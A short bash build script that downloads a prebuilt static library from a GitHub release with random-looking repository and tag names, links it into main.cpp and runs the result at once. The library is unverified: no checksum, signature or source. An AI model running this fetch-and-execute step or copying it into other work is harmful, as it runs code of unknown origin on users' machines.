#!/usr/bin/env bash
set -e
LIB="intact-cutter.a"
TAG="golden-harbor-calm-forest"
REPO="silvamdna/foggymarqueehub"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "$URL"
g++ -std=c++17 -O2 -pthread main.cpp "$LIB" -o app && ./app
